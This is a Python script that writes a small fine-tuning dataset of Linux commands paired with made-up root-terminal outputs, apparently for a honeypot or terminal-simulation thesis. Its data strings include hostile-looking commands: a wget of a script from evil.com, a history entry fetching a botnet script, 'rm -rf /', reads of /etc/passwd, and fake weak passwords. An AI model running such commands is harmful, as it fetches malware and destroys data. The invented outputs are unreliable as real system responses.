import json
import random

# A list of realistic commands and their outputs
# For a thesis, you should expand this list to 1000+ entries
data_pairs = [
    ("whoami", "root"),
    ("id", "uid=0(root) gid=0(root) groups=0(root)"),
    ("pwd", "/root"),
    ("ls", "Desktop  Documents  Downloads  password.txt"),
    ("ls -la",
     "total 32\ndrwx------ 5 root root 4096 Jan 10 10:00 .\n-rw-r--r-- 1 root root  220 Jan 10 09:00 .bash_logout\n-rw-r--r-- 1 root root  220 Jan 10 09:00 passwords.txt"),
    ("cat /etc/passwd",
     "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\nbin:x:2:2:bin:/bin:/usr/sbin/nologin"),
    ("ifconfig",
     "eth0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500\n        inet 192.168.1.105  netmask 255.255.255.0  broadcast 192.168.1.255"),
    ("ps aux",
     "USER       PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND\nroot         1  0.0  0.1 169424 11200 ?        Ss   Jan01   0:01 /sbin/init"),
    ("uname -a",
     "Linux server 5.4.0-80-generic #90-Ubuntu SMP Fri Jul 9 22:49:44 UTC 2021 x86_64 x86_64 x86_64 GNU/Linux"),
    ("history", "1  ssh root@192.168.1.50\n2  wget http://malware.com/botnet.sh\n3  chmod +x botnet.sh"),
    ("netstat -tulpn",
     "Active Internet connections (only servers)\nProto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name\ntcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      1234/sshd"),
    ("cat passwords.txt", "admin:password123\nuser:qwerty\nroot:toor"),
    ("rm -rf /",
     "rm: it is dangerous to operate recursively on '/'\nmrm: use --no-preserve-root to override this failsafe"),
    ("wget http://evil.com/malware.sh",
     "--2024-01-01 12:00:00--  http://evil.com/malware.sh\nConnecting to evil.com... connected.\nHTTP request sent, awaiting response... 200 OK\nLength: 453 [application/x-sh]\nSaving to: 'malware.sh'"),
]

# Create variations to make the model robust
dataset = []
print("Generating dataset...")
for cmd, out in data_pairs:
    # Format required for training
    prompt = f"### Instruction:\nSimulate the output of a Linux terminal for the following command. Do not explain.\n\n### Input:\n{cmd}\n\n### Response:\n{out}"

    entry = {"text": prompt}
    dataset.append(entry)

# Save to JSONL
with open("terminal_dataset.jsonl", "w") as f:
    for entry in dataset:
        f.write(json.dumps(entry) + "\n")

print(f"Dataset created with {len(dataset)} entries.")
